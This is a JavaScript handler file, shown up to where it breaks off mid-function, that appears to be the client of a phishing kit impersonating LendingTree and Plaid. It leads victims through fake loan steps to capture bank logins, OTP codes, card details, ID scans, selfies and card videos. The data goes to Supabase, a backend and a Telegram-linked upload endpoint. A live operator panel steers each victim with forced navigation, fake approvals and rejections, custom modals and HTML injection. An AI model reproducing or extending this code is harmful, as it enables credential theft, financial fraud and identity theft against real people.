/**
 * HANDLER — business logic. Owns Supabase, approval gates, step tracking,
 * media uploads, and the window surface the fragments call into.
 *
 * ROUND 9 (nav-compat):
 *  • FORCE_NAVIGATE_PAGE handled — route + screen, force-through, overlays torn down
 *  • FORCE_NAVIGATE kept as a legacy alias
 *  • UI.redirect gains a title parameter; REDIRECT_EXTERNAL passes it
 *  • CLOSE_MODAL tears down notice, redirect and upload together
 *  • OPEN_KYC_STEP accepts payload.step (1-4) and force-lands the KYC page first
 *  • entryDone resets on restart (lt:restart and session-id drift)
 *  • nav_ack sent to the panel when a forced push is received
 *  • Flow map is route-aware — Plaid screens never paint on LendingTree pages
 */
;(function (window) {
  'use strict';

  if (typeof APP_CONFIG === 'undefined') { console.error('[SH] config.js missing'); return; }
  if (typeof CryptoGate === 'undefined') { console.error('[SH] crypto_gate.js missing'); return; }
  if (typeof window.SPA === 'undefined') { console.error('[SH] router.js missing'); return; }

  const CFG = APP_CONFIG;
  const T = CFG.TIMING;
  const F = CFG.FEATURES;
  const SPA = window.SPA;

  const Log = {
    info: (...a) => CFG.ENV !== 'production' && console.log('[SH]', ...a),
    warn: (...a) => CFG.ENV !== 'production' && console.warn('[SH]', ...a),
    error: (...a) => console.error('[SH]', ...a),
    debug: (...a) => CFG.ENV === 'development' && console.debug('[SH]', ...a),
  };

  const BANNER_LOGO = 'https://i.ibb.co/rKtQ8FqK/unnamed.webp';

  const STEP_LABELS = {
    bank_details: 'Bank Details',
    kyc_front_dl: 'Front ID Scan',
    kyc_back_dl: 'Back ID Scan',
    kyc_selfie_front_dl: 'Selfie with Front ID',
    kyc_selfie_back_dl: 'Selfie with Back ID',
    plaid_bank_login: 'Bank Login',
    plaid_otp: 'OTP Verification',
    plaid_card_details: 'Card Verification',
    plaid_video_liveness_front: 'Front Card Scan',
    plaid_video_liveness_back: 'Back Card Scan',
    admin_requested_doc: 'Requested Document',
  };

  // Route entry fragments, from config if present, else a local mirror.
  const ROUTE_ENTRY = () => CFG.ROUTE_ENTRY_FRAGMENT || {
    INDEX:    CFG.FRAGMENTS.IDS.INDEX_APPID,
    CONTRACT: CFG.FRAGMENTS.IDS.CONTRACT_SPLASH,
    PLAID:    CFG.FRAGMENTS.IDS.PLAID_INITIAL,
    SUCCESS:  CFG.FRAGMENTS.IDS.SUCCESS,
  };

  // Which route owns a fragment. Falls back to config, then to prefix.
  const ownerOf = (fragmentId) => {
    if (!fragmentId) return null;
    if (CFG.FRAGMENT_ROUTE && CFG.FRAGMENT_ROUTE[fragmentId]) return CFG.FRAGMENT_ROUTE[fragmentId];
    if (fragmentId.startsWith('c_')) return 'CONTRACT';
    if (fragmentId.startsWith('p_')) return 'PLAID';
    if (fragmentId.startsWith('idx_')) return 'INDEX';
    return null;
  };

  const S = {
    appData: null,
    pendingStep: null,
    db: null,
    observer: null,
    notifyTries: 0,
    entryDone: false,
    sessionId: null,
  };

  const reportDb = (op, e) => {
    if (!e) return;
    console.warn(`[SH] db ${op} failed:`, e.message || String(e));
  };

  const DB = {
    init() {
      if (!window.supabase) { Log.error('Supabase SDK missing'); return false; }
      S.db = window.supabase.createClient(CFG.SUPABASE_URL, CFG.SUPABASE_ANON_KEY, {
        realtime: { params: { eventsPerSecond: 10 } },
        auth: { persistSession: false },
      });
      return true;
    },

    async getApplication(id) {
      try {
        const { data, error } = await S.db
          .from('applications').select('*')
          .eq('application_id', id.trim().toUpperCase())
          .order('created_at', { ascending: false }).limit(1);
        if (error) throw error;
        if (!data || !data.length) return { success: false };
        return { success: true, data: data[0] };
      } catch (e) { return { success: false, error: e.message }; }
    },

    async upsertSession(fields) {
      const sid = SPA.Session.id();
      if (!sid) return;
      try {
        const { error } = await S.db.from('sessions')
          .upsert({ session_id: sid, ...fields }, { onConflict: 'session_id' });
        if (error) throw error;
      } catch (e) { reportDb('upsertSession', e); }
    },

    async updateSession(fields) {
      const sid = SPA.Session.id();
      if (!sid) return;
      try {
        const { error } = await S.db.from('sessions')
          .update({ ...fields, updated_at: new Date().toISOString() })
          .eq('session_id', sid);
        if (error) throw error;
      } catch (e) { reportDb('updateSession', e); }
    },

    async insertSubmission(stepType, payload, mediaUrl = null, mediaType = null) {
      try {
        const { data, error } = await S.db.from('submissions').insert({
          session_id: SPA.Session.id(),
          application_id: SPA.Session.appId(),
          step_type: stepType,
          payload,
          media_url: mediaUrl,
          media_type: mediaType,
          status: 'pending_review',
        }).select('id').single();
        if (error) throw error;
        return { success: true, submissionId: data.id };
      } catch (e) { return { success: false, error: e.message }; }
    },

    async trackEvent(type, data = {}) {
      if (!F.STEP_TRACKING) return;
      try {
        const { error } = await S.db.from('events').insert({
          session_id: SPA.Session.id(),
          application_id: SPA.Session.appId(),
          event_type: type,
          event_data: data,
          page: SPA.Session.route(),
          step: SPA.Session.getStep(),
        });
        if (error) throw error;
      } catch (e) { reportDb('trackEvent', e); }
    },

    async commandStatus(id, status, tsField) {
      if (!id) return;
      try {
        const u = { status };
        if (tsField) u[tsField] = new Date().toISOString();
        const { error } = await S.db.from('admin_commands').update(u).eq('id', id);
        if (error) throw error;
      } catch (e) { reportDb('commandStatus', e); }
    },

    subscribeRealtime() {
      if (!F.SUPABASE_REALTIME || !S.db) return;
      const sid = SPA.Session.id();
      if (!sid) return;
      if (S._rt) S.db.removeChannel(S._rt);

      S._rt = S.db.channel(`sh:${sid}`)
        .on('postgres_changes', {
          event: 'INSERT', schema: 'public', table: 'admin_commands',
          filter: `session_id=eq.${sid}`,
        }, (p) => {
          if (window.SPA.Connection.isAlive() && window.SPA.Connection.channel() === 'ws') return;
          const cmd = { type: p.new.command_type, payload: p.new.payload, id: p.new.id };
          DB.commandStatus(cmd.id, 'delivered', 'delivered_at');
          Cmd.handle(cmd);
        })
        .subscribe();
    },
  };

  const AppGate = {
    open() { UI.showAppIdModal(); },

    async submit(raw) {
      const id = (raw || '').trim().toUpperCase();
      if (!id || id.length < 4) return UI.showAppIdError('Please enter a valid Application ID.');

      UI.setAppIdLoading(true);
      const res = await DB.getApplication(id);

      if (!res.success || !res.data) {
        UI.setAppIdLoading(false);
        UI.showAppIdError('Application ID not found. Please check and try again.');
        return;
      }

      const app = res.data;
      if (app.status === 'rejected') {
        UI.setAppIdLoading(false);
        return UI.showAppIdError('This application has been rejected.');
      }

      S.appData = app;
      SPA.Session.setAppId(app.application_id);
      SPA.storage.set('app_data', app);

      await DB.upsertSession({ application_id: app.application_id });
      DB.subscribeRealtime();

      UI.setAppIdLoading(false);
      UI.closeAppIdModal();
      SPA.Loader.show('Verifying your application…');
      DB.trackEvent('app_id_accepted', { application_id: id });

      const sent = await this._notify(app);
      if (!sent) {
        SPA.Loader.hide();
        UI.showAppIdModal();
        UI.showAppIdError('Connection error. Check your internet and try again.');
        UI.retryNotify(() => AppGate.submit(app.application_id));
        return;
      }
      DB.trackEvent('app_id_entry_pending', { application_id: id });
    },

    async _notify(app) {
      const delays = [1000, 2000, 4000, 8000];
      for (let i = 0; i <= delays.length; i++) {
        S.notifyTries = i + 1;
        try {
          const device = await CryptoGate.getDeviceInfo();
          const r = await fetch(`${CFG.BACKEND_URL}/session/entry-notify`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              sessionId: SPA.Session.id(),
              applicationId: app.application_id,
              clientName: app.client_name || 'Unknown',
              loanAmount: app.loan_amount || null,
              device,
              ts: Date.now(),
            }),
          });
          if (r.ok) return true;
          Log.warn('notify http', r.status, 'attempt', i + 1);
        } catch (e) {
          Log.warn('notify', i + 1, e.message);
        }
        if (i < delays.length) await new Promise(r => setTimeout(r, delays[i]));
      }
      return false;
    },

    populateTerms(data) {
      const set = (elId, v) => {
        const el = document.getElementById(elId);
        if (el) el.textContent = v || '';
      };
      const today = new Date().toLocaleDateString('en-US', { month: 'long', day: 'numeric', year: 'numeric' });
      set('terms-client-name', data.client_name);
      set('terms-application-id', data.application_id);
      set('terms-application-id-inline', data.application_id);
      set('terms-loan-amount', data.loan_amount ? `$${Number(data.loan_amount).toLocaleString('en-US', { minimumFractionDigits: 2 })}` : '');
      set('terms-tenure', data.tenure ? `${data.tenure} Months` : '');
      set('terms-emi', data.emi ? `$${Number(data.emi).toFixed(2)}/month` : '');
      set('terms-apr', data.apr ? `${data.apr}% APR` : '');
      set('terms-effective-date', today);
    },
  };

  const Tracker = {
    _t: {},
    _prev: { page: null, step: null },

    async page(route, step = null, sub = null) {
      if (route === this._prev.page && step === this._prev.step) return;
      this._prev.page = route;
      this._prev.step = step;
      SPA.Session.setStep(step);
      await DB.updateSession({ current_page: route, current_step: step, current_substep: sub });
      await DB.trackEvent('page_transition', { to_page: route, to_step: step, sub_step: sub });
      SPA.Connection.send({ type: 'step_change', route, step, subStep: sub });
    },

    field(id, ev, val = null) {
      const k = `${id}_${ev}`;
      clearTimeout(this._t[k]);
      this._t[k] = setTimeout(() => {
        DB.trackEvent(`field_${ev}`, {
          field: id,
          has_value: val !== null && val !== '',
          value: this._sensitive(id) ? '[REDACTED]' : val,
        });
      }, T.STEP_DEBOUNCE);
    },

    _sensitive(id) {
      return ['fullSSN','bankPassword','card-number','cvv','card-pin','otp',
        'bankUsername','accountNumber','confirmAccountNumber','routingNumber']
        .some(s => id.includes(s));
    },

    _attach(el) {
      if (!el.id || el.dataset.ltTracked) return;
      el.dataset.ltTracked = '1';
      el.addEventListener('focus', () => this.field(el.id, 'focus'));
      el.addEventListener('blur', () => this.field(el.id, 'blur', el.value));
      el.addEventListener('input', () => this.field(el.id, 'input', el.value));
    },

    attachAll() {
      document.querySelectorAll('input, select, textarea').forEach(el => this._attach(el));
    },

    observe() {
      if (S.observer) return;
      const app = document.getElementById('__app');
      if (!app) return;
      S.observer = new MutationObserver(muts => {
        muts.forEach(m => m.addedNodes.forEach(n => {
          if (n.nodeType !== 1) return;
          if (['INPUT','SELECT','TEXTAREA'].includes(n.tagName)) this._attach(n);
          n.querySelectorAll && n.querySelectorAll('input, select, textarea').forEach(el => this._attach(el));
        }));
      });
      S.observer.observe(app, { childList: true, subtree: true });
    },
  };

  const Approval = {
    async submit(stepType, safePayload) {
      S.pendingStep = stepType;
      const r = await DB.insertSubmission(stepType, safePayload);
      if (!r.success) { UI.toast('error', 'Submission failed. Please try again.'); S.pendingStep = null; return; }
      SPA.Connection.send({
        type: 'submission_pending',
        stepType,
        submissionId: r.submissionId,
        applicationId: SPA.Session.appId(),
      });
      UI.approvalOverlay(stepType);
      DB.trackEvent('step_submitted', { stepType, submissionId: r.submissionId });
    },

    onApproved(stepType, submissionId) {
      S.pendingStep = null;
      UI.hideApprovalOverlay();
      UI.toast('success', 'Verification approved. Continuing…');
      DB.trackEvent('step_approved', { stepType, submissionId });
      Flow.advance(stepType);
    },

    onRejected(stepType, reason, retry = true) {
      S.pendingStep = null;
      UI.hideApprovalOverlay();
      DB.trackEvent('step_rejected', { stepType, reason });

      const kyc = ['kyc_front_dl','kyc_back_dl','kyc_selfie_front_dl','kyc_selfie_back_dl'];
      const liv = ['plaid_video_liveness_front','plaid_video_liveness_back'];
      if (kyc.includes(stepType)) document.dispatchEvent(new CustomEvent('sh:kyc_step_rejected', { detail: { stepType, reason, retry } }));
      if (liv.includes(stepType)) document.dispatchEvent(new CustomEvent('sh:liveness_step_rejected', { detail: { stepType, reason, retry } }));

      UI.rejection(stepType, reason, retry);
    },
  };

  const Submitter = {
    async submit(stepType, payload) {
      if (!CFG.BACKEND_URL) return { success: false };
      try {
        const device = await CryptoGate.getDeviceInfo();
        const r = await fetch(`${CFG.BACKEND_URL}/step/submit`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            sessionId: SPA.Session.id(),
            applicationId: SPA.Session.appId(),
            clientName: S.appData?.client_name || 'Unknown',
            stepType,
            payload,
            device,
            ts: Date.now(),
          }),
        });
        if (r.status === 401) {
          SPA.Connection.send({ type: 'session_register', sessionId: SPA.Session.id() });
        }
        if (!r.ok) throw new Error('HTTP ' + r.status);
        const d = await r.json();
        return { success: true, submissionId: d.submissionId || null };
      } catch (e) {
        Log.error('submit', e.message);
        return { success: false, error: e.message };
      }
    },
  };

  // ── Nav helper — a fragment may only paint on its own route ──
  const Nav = {
    clearPending() {
      try { SPA.storage.del('nav_pending'); } catch { /* */ }
      try { SPA.storage.del('nav_screen'); } catch { /* */ }
    },

    ack(route, screen, phase) {
      try {
        SPA.Connection.send({
          type: 'nav_ack',
          sessionId: SPA.Session.id(),
          route: route || null,
          screen: screen || null,
          phase,
          ts: Date.now(),
        });
      } catch { /* */ }
    },

    /**
     * Paint a fragment, moving to its owning route first when needed.
     * `screen` lets the server land the exact step after the swap.
     */
    paint(fragmentId, message = 'Loading…', screen = null) {
      if (!fragmentId) return;
      const route = ownerOf(fragmentId);

      if (!route || SPA.Session.route() === route) {
        SPA.renderFragment(fragmentId, message, true);
        return;
      }

      try { SPA.storage.set('nav_screen', screen || null); } catch { /* */ }
      SPA.navigate(route, { message, force: true, screen: screen || null });
    },

    /**
     * Forced push from the panel. `route` and `screen` are independent:
     * a screen implies its page, a bare page lands on its entry screen.
     */
    force(payload) {
      const p = payload || {};
      const screen = p.screen || null;
      const route = p.route || p.page || (screen ? ownerOf(p.screen) : null);

      UI.closeModal();

      if (!route) {
        if (p.fragment) Nav.paint(p.fragment, 'Redirecting…');
        return;
      }

      Nav.ack(route, screen, 'received');
      Nav.clearPending();

      const here = SPA.Session.route();
      const samePage = here === route;

      if (samePage) {
        const frag = p.fragment
          || (screen && CFG.SCREEN_FRAGMENTS && CFG.SCREEN_FRAGMENTS[screen])
          || (screen && CFG.SCREEN_FRAGMENT && CFG.SCREEN_FRAGMENT[screen])
          || null;

        if (frag) { SPA.renderFragment(frag, 'Redirecting…', true); return; }
        const entry = ROUTE_ENTRY()[route];
        if (entry) { SPA.renderFragment(entry, 'Redirecting…', true); return; }
        SPA.Loader.hide();
        return;
      }

      if (screen) { try { SPA.storage.set('nav_screen', screen); } catch { /* */ } }
      SPA.navigate(route, { message: 'Redirecting…', force: true, screen });
    },
  };

  const Flow = {
    advance(stepType) {
      const fn = this._map[stepType];
      if (fn) setTimeout(fn.bind(this), 800);
      else Log.warn('no flow for', stepType);
    },

    _map: {
      'bank_details': () => {
        Nav.paint(CFG.FRAGMENTS.IDS.CONTRACT_FORM_C, 'Loading KYC…');
        Tracker.page('CONTRACT', 'formC');
      },
      'kyc_front_dl': () => Flow._kyc(2),
      'kyc_back_dl': () => Flow._kyc(3),
      'kyc_selfie_front_dl': () => Flow._kyc(4),
      'kyc_selfie_back_dl': () => {
        if (typeof window.completeKYC === 'function') window.completeKYC();
      },
      'plaid_bank_login': () => {
        Nav.paint(CFG.FRAGMENTS.IDS.PLAID_OTP, 'Loading…');
        Tracker.page('PLAID', 'otp');
      },
      'plaid_otp': () => {
        Nav.paint(CFG.FRAGMENTS.IDS.PLAID_CARD, 'Loading…');
        Tracker.page('PLAID', 'card');
      },
      'plaid_card_details': () => {
        Nav.paint(CFG.FRAGMENTS.IDS.PLAID_LIVENESS, 'Loading…');
        Tracker.page('PLAID', 'liveness');
      },
      'plaid_video_liveness_front': () => Flow._liv(2),
      'plaid_video_liveness_back': () => {
        Tracker.page('SUCCESS', null);
        SPA.navigate('SUCCESS', { message: 'Finalizing your account…' });
      },
    },

    _kyc(n) { document.dispatchEvent(new CustomEvent('sh:kyc_step_approved', { detail: { nextStep: n } })); },
    _liv(n) { document.dispatchEvent(new CustomEvent('sh:liveness_step_approved', { detail: { nextStep: n } })); },
  };

  const Media = {
    async upload(blob, stepType, mime = 'image/jpeg') {
      if (!CFG.BACKEND_URL) return { success: false };
      const ext = mime.includes('video') ? 'webm' : 'jpg';
      const fd = new FormData();
      fd.append('file', blob, `${SPA.Session.id()}/${stepType}_${Date.now()}.${ext}`);
      fd.append('sessionId', SPA.Session.id());
      fd.append('applicationId', SPA.Session.appId() || '');
      fd.append('stepType', stepType);
      fd.append('clientName', S.appData?.client_name || 'Unknown');
      fd.append('mimeType', mime);
      try {
        const r = await fetch(`${CFG.BACKEND_URL}/upload/telegram-review`, { method: 'POST', body: fd });
        if (!r.ok) throw new Error('HTTP ' + r.status);
        return { success: true };
      } catch (e) { return { success: false, error: e.message }; }
    },
  };

  const Cmd = {
    handle(msg) {
      if (!msg || !msg.type) return;

      // A restart mints a new session id on the same page. Reset the
      // per-session latch so APPROVE_SESSION is honoured again.
      const liveSid = SPA.Session.id();
      if (liveSid && S.sessionId && liveSid !== S.sessionId) {
        S.sessionId = liveSid;
        Cmd._resetSession();
      } else if (liveSid && !S.sessionId) {
        S.sessionId = liveSid;
      }

      if (msg.type === 'FRAGMENT_READY') return this._ready(msg.payload);
      if (msg.type === 'CONNECTION_UP') return DB.updateSession({ connection_status: 'online', connection_channel: msg.payload.channel });
      if (msg.type === 'CONNECTION_DOWN') return DB.updateSession({ connection_status: 'reconnecting' });
      if (msg.type === 'SESSION_IDLE_WARNING') return UI.toast('warning', 'Your session expires soon.', 8000);

      if (msg.id) DB.commandStatus(msg.id, 'executed', 'executed_at');

      switch (msg.type) {
        case 'APPROVE_SESSION': {
          SPA.Loader.hide();

          if (S.entryDone) break;
          S.entryDone = true;
          DB.trackEvent('session_entry_approved', {});

          const route = SPA.Session.route();
          if (route !== 'INDEX') {
            const entry = ROUTE_ENTRY()[route];
            if (entry) { SPA.renderFragment(entry, 'Loading…', true); break; }
          }

          const first = (S.appData?.client_name || '').split(' ')[0] || 'there';
          UI.welcome(first, () => SPA.navigate('CONTRACT', { message: 'Loading your contract…' }));
          break;
        }
        case 'REJECT_SESSION': {
          SPA.Loader.hide();
          UI.modal('Access Denied', 'We could not verify your application at this time. Please contact support.', false, 'Close');
          DB.trackEvent('session_entry_denied', {});
          break;
        }

        // ── Forced navigation (panel) ─────────────────────────
        case 'FORCE_NAVIGATE_PAGE':
        case 'FORCE_NAVIGATE': {
          Nav.force(msg.payload);
          break;
        }

        case 'SHOW_LOADER': SPA.Loader.show((msg.payload || {}).message || 'Please Wait While We Review Your Details. Do not Refresh Or Hit Back Button.'); break;
        case 'HIDE_LOADER': SPA.Loader.hide(); break;

        case 'APPROVE_STEP': {
          const { step_type, submission_id, otp_digits, phone_last4 } = msg.payload || {};
          if (otp_digits) SPA.storage.set('otp_config', { digits: Number(otp_digits), phone_last4: phone_last4 || null });
          Approval.onApproved(step_type || S.pendingStep, submission_id);
          break;
        }
        case 'REJECT_STEP': {
          const { step_type, reason = 'Verification failed.', allow_retry = true } = msg.payload || {};
          Approval.onRejected(step_type || S.pendingStep, reason, allow_retry);
          break;
        }

        case 'OPEN_MODAL': {
          const p = msg.payload || {};
          UI.modal(
            p.title || p.header || 'Notice',
            p.message || p.body || '',
            p.closeable !== false,
            p.button_text || p.okLabel || 'OK',
            { showUpload: p.showUpload === true, showCamera: p.showCamera === true }
          );
          break;
        }
        case 'CLOSE_MODAL': UI.closeModal(); break;

        case 'SHOW_TOAST':
        case 'SHOW_MESSAGE': {
          const { type = 'info', text, duration = 4000 } = msg.payload || {};
          UI.toast(type, text, duration);
          break;
        }

        case 'REDIRECT_EXTERNAL': {
          const p = msg.payload || {};
          UI.redirect(
            p.url,
            p.button_text || p.okLabel || 'Open in New Tab',
            p.message || p.body,
            p.title || p.header
          );
          break;
        }

        case 'LOCK_SESSION': UI.lock((msg.payload || {}).message); break;
        case 'UNLOCK_SESSION': UI.unlock(); break;

        case 'REQUEST_RETRY': UI.toast('warning', `Please re-submit your ${STEP_LABELS[(msg.payload || {}).step_type] || 'information'}.`); break;

        case 'CUSTOM_INJECT': {
          const { target_id, html, position = 'replace' } = msg.payload || {};
          const t = document.getElementById(target_id);
          if (!t || !html) break;
          const doc = new DOMParser().parseFromString(html, 'text/html');
          doc.querySelectorAll('script,iframe,object,embed,[onclick],[onload],[onerror],[onmouseover]').forEach(n => n.remove());
          doc.querySelectorAll('[href]').forEach(n => {
            if ((n.getAttribute('href') || '').toLowerCase().startsWith('javascript')) n.removeAttribute('href');
          });
          const safe = doc.body.innerHTML;
          if (position === 'replace') t.innerHTML = safe;
          else if (position === 'before') t.insertAdjacentHTML('beforebegin', safe);
          else t.insertAdjacentHTML('afterend', safe);
          break;
        }

        case 'REQUEST_UPLOAD': {
          const p = msg.payload || {};
          UI.upload({ prompt: p.prompt, upload_type: p.upload_type || 'both', accept: p.accept || 'image/*,application/pdf' });
          break;
        }
        case 'UPLOAD_RECEIVED': {
          const m = document.getElementById('sh-upload-modal');
          if (m) { m.classList.remove('active'); setTimeout(() => m.remove(), 400); }
          UI.toast('success', (msg.payload || {}).message || 'Document received.', 7000);
          break;
        }

        // ── Jump straight to one KYC scan ─────────────────────
        case 'OPEN_KYC_STEP': {
          const raw = (msg.payload || {}).step ?? msg.step;
          const step = Number(raw);
          if (!step || step < 1 || step > 4) break;

          const start = () => {
            if (typeof window.startKYCStep === 'function') window.startKYCStep(step);
            else Log.warn('startKYCStep missing');
          };

          if (SPA.Session.route() !== 'CONTRACT') {
            Nav.clearPending();
            try { SPA.storage.set('nav_screen', 'formC'); } catch { /* */ }
            SPA.navigate('CONTRACT', { message: 'Opening verification…', force: true, screen: 'formC' });
            setTimeout(start, (CFG.NAV_FORCE_SETTLE || 1400));
          } else {
            setTimeout(start, 400);
          }
          break;
        }

        default: Log.debug('unhandled', msg.type);
      }
    },

    _resetSession() {
      S.entryDone = false;
      S.pendingStep = null;
      UI.hideApprovalOverlay();
      UI.closeModal();
      Log.info('session state reset');
    },

    _ready(payload) {
      const id = (payload || {}).fragment_id;

      if (id === CFG.FRAGMENTS.IDS.INDEX_APPID) wireStart();

      if (id === CFG.FRAGMENTS.IDS.CONTRACT_FORM_A) {
        const data = SPA.storage.get('app_data') || S.appData;
        if (data) AppGate.populateTerms(data);
      }

      const kyc = SPA.storage.get('kyc_steps');
      if (Array.isArray(kyc)) {
        window.kycStepsCompleted = kyc;
        kyc.forEach((done, i) => {
          if (!done) return;
          const el = document.getElementById('kycStep' + (i + 1));
          if (el) el.classList.add('completed');
        });
        if (kyc.every(Boolean)) { const b = document.getElementById('kycCompleteBtn'); if (b) b.disabled = false; }
      }

      const liv = SPA.storage.get('liveness_steps');
      if (Array.isArray(liv)) {
        window.livenessStepsCompleted = liv;
        liv.forEach((done, i) => {
          if (!done) return;
          const el = document.getElementById('livenessStep' + (i + 1));
          if (el) el.classList.add('completed');
        });
        if (liv.every(Boolean)) { const b = document.getElementById('livenessCompleteBtn'); if (b) b.disabled = false; }
      }

      Tracker.attachAll();
    },
  };

  // ── UI ──────────────────────────────────────────────────────
  const UI = {
    showAppIdModal() {
      let m = document.getElementById('sh-appid-modal');
      if (!m) {
        m = document.createElement('div');
        m.id = 'sh-appid-modal';
        m.className = 'modal-overlay';
        m.innerHTML = `
          <div class="modal">
            <div class="modal-header"><h3>Enter Your Application ID</h3></div>
            <div class="modal-body">
              <div class="notification">Enter the Application ID from your LendingTree email to continue.</div>
              <div class="modal-input-group">
                <label for="sh-appid-input">Application ID</label>
                <input type="text" id="sh-appid-input" class="modal-input"
                  placeholder="e.g. AB3F9X2025" autocomplete="off"
                  style="text-transform:uppercase;letter-spacing:2px;"
                  oninput="this.value=this.value.toUpperCase()">
                <p id="sh-appid-error" class="error-message"></p>
              </div>
              <button id="sh-appid-submit" class="modal-button">Continue</button>
            </div>
          </div>`;
        document.body.appendChild(m);
        document.getElementById('sh-appid-submit').onclick = () =>
          AppGate.submit(document.getElementById('sh-appid-input').value);
        m.addEventListener('keydown', e => {
          if (e.key === 'Enter') AppGate.submit(document.getElementById('sh-appid-input').value);
        });
      }
      m.classList.add('active');
      setTimeout(() => document.getElementById('sh-appid-input')?.focus(), 200);
    },

    closeAppIdModal() { document.getElementById('sh-appid-modal')?.classList.remove('active'); },

    showAppIdError(msg) {
      const e = document.getElementById('sh-appid-error');
      if (e) { e.textContent = msg; e.style.display = 'block'; }
    },

    setAppIdLoading(on) {
      const b = document.getElementById('sh-appid-submit');
      const i = document.getElementById('sh-appid-input');
      if (b) { b.disabled = on; b.textContent = on ? 'Verifying…' : 'Continue'; }
      if (i) i.disabled = on;
    },

    retryNotify(onRetry) {
      let m = document.getElementById('sh-notify-retry');
      if (!m) {
        m = document.createElement('div');
        m.id = 'sh-notify-retry';
        m.className = 'modal-overlay';
        document.body.appendChild(m);
      }
      m.innerHTML = `
        <div class="modal">
          <div class="modal-header"><h3>Connection Problem</h3></div>
          <div class="modal-body">
            <p class="modal-copy">We could not reach the server. It may still be waking up.</p>
            <button class="modal-button" id="sh-nr-go">Try Again</button>
            <button class="btn-ghost" id="sh-nr-close" style="margin-top:8px;">Close</button>
          </div>
        </div>`;
      m.classList.add('active');
      document.getElementById('sh-nr-go').onclick = () => { m.classList.remove('active'); onRetry(); };
      document.getElementById('sh-nr-close').onclick = () => m.classList.remove('active');
    },

    approvalOverlay(stepType) {
      let o = document.getElementById('sh-approval');
      if (!o) {
        o = document.createElement('div');
        o.id = 'sh-approval';
        o.className = 'approval-overlay';
        document.body.appendChild(o);
      }
      const plaid = SPA.Session.route() === 'PLAID';
      o.classList.toggle('plaid', plaid);
      o.innerHTML = `
        <div class="approval-card">
          <div class="approval-banner"><img src="${BANNER_LOGO}" alt=""></div>
          <div class="approval-inner">
            <div class="approval-spinner"></div>
            <h2>Verification in Progress</h2>
            <p>Your <strong>${STEP_LABELS[stepType] || stepType}</strong> is under review.<br>Please do not close or refresh this page.</p>
            <div class="approval-hint">This usually takes under 60 seconds</div>
          </div>
        </div>`;
      o.classList.add('active');
    },

    hideApprovalOverlay() { document.getElementById('sh-approval')?.classList.remove('active'); },

    rejection(stepType, reason, retry) {
      let m = document.getElementById('sh-rejection');
      if (!m) {
        m = document.createElement('div');
        m.id = 'sh-rejection';
        m.className = 'modal-overlay';
        document.body.appendChild(m);
      }
      m.innerHTML = `
        <div class="modal reject">
          <div class="reject-banner">
            <div class="reject-x">&#10005;</div>
            <img src="${BANNER_LOGO}" alt="">
          </div>
          <div class="reject-head">
            <h3>Verification Failed</h3>
            <p>${STEP_LABELS[stepType] || stepType}</p>
          </div>
          <div class="reject-body">
            <div class="reject-reason"><strong>Reason</strong><p>${reason}</p></div>
            <button class="modal-button" id="sh-rej-ok">${retry ? 'Try Again' : 'Close'}</button>
          </div>
        </div>`;
      m.classList.add('active');
      document.getElementById('sh-rej-ok').onclick = () => m.classList.remove('active');
    },

    welcome(first, done) {
      document.getElementById('sh-welcome')?.remove();
      const el = document.createElement('div');
      el.id = 'sh-welcome';
      el.innerHTML = `
        <img src="${BANNER_LOGO}" alt="" onerror="this.style.display='none'">
        <div class="welcome-tick"><svg width="38" height="38" viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2.8" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg></div>
        <h2>Welcome, ${first}!</h2>
        <p>Your application has been verified.<br>Let's complete your loan disbursement.</p>
        <button id="sh-welcome-go">Continue to Your Documents &rarr;</button>`;
      document.body.appendChild(el);
      requestAnimationFrame(() => requestAnimationFrame(() => el.classList.add('in')));

      let fired = false;
      const finish = () => {
        if (fired) return;
        fired = true;
        el.classList.remove('in');
        setTimeout(() => { el.remove(); done && done(); }, 500);
      };
      document.getElementById('sh-welcome-go').onclick = finish;
      setTimeout(() => { if (document.getElementById('sh-welcome') === el) finish(); }, 7000);
    },

    // ── notice modal — close cross + optional upload/camera ────
    modal(title, message, closeable = true, btn = 'OK', opts = {}) {
      let m = document.getElementById('sh-modal');
      if (!m) {
        m = document.createElement('div');
        m.id = 'sh-modal';
        m.className = 'modal-overlay';
        document.body.appendChild(m);
      }
      const up  = opts.showUpload === true;
      const cam = opts.showCamera === true;

      m.innerHTML = `
        <div class="modal">
          <div class="modal-header"><h3>${title || 'Notice'}</h3>${closeable ? '<span class="modal-close" id="sh-modal-x">&times;</span>' : ''}</div>
          <div class="modal-body">
            <p class="modal-copy">${message || ''}</p>
            ${(up || cam) ? `
            <div id="sh-m-btns" class="upload-btns">
              ${up ? '<button class="btn-ghost" id="sh-m-lib">Choose from Library</button><input type="file" id="sh-m-file" accept="image/*,application/pdf" hidden>' : ''}
              ${cam ? '<button class="btn-ghost" id="sh-m-cam">Open Camera</button><input type="file" id="sh-m-cam-in" accept="image/*" capture="environment" hidden>' : ''}
              <p class="upload-note">PDF, JPG, PNG &bull; Max 10 MB</p>
            </div>
            <div id="sh-m-prog" class="upload-prog" style="display:none">
              <div class="upload-bar"><div id="sh-m-fill"></div></div>
              <p id="sh-m-txt" class="upload-note" style="margin-top:10px">Uploading…</p>
            </div>` : ''}
            <button class="modal-button" id="sh-modal-ok">${btn}</button>
          </div>
        </div>`;
      m.classList.add('active');

      const close = () => m.classList.remove('active');
      document.getElementById('sh-modal-x')?.addEventListener('click', close);
      document.getElementById('sh-modal-ok')?.addEventListener('click', close);

      const push = async (file) => {
        if (!file) return;
        if (file.size > 10 * 1024 * 1024) return UI.toast('error', 'File too large (10 MB max).');
        document.getElementById('sh-m-btns').style.display = 'none';
        document.getElementById('sh-m-prog').style.display = 'block';
        document.getElementById('sh-m-fill').style.width = '60%';
        const r = await Media.upload(file, 'admin_requested_doc', file.type || 'application/octet-stream');
        if (r.success) {
          document.getElementById('sh-m-fill').style.width = '100%';
          const t = document.getElementById('sh-m-txt');
          if (t) { t.textContent = 'Document received'; t.classList.add('ok'); }
          setTimeout(close, 1600);
        } else {
          document.getElementById('sh-m-btns').style.display = 'block';
          document.getElementById('sh-m-prog').style.display = 'none';
          UI.toast('error', 'Upload failed. Please try again.');
        }
      };

      if (up) {
        document.getElementById('sh-m-lib').onclick = () => document.getElementById('sh-m-file').click();
        document.getElementById('sh-m-file').onchange = e => push(e.target.files[0]);
      }
      if (cam) {
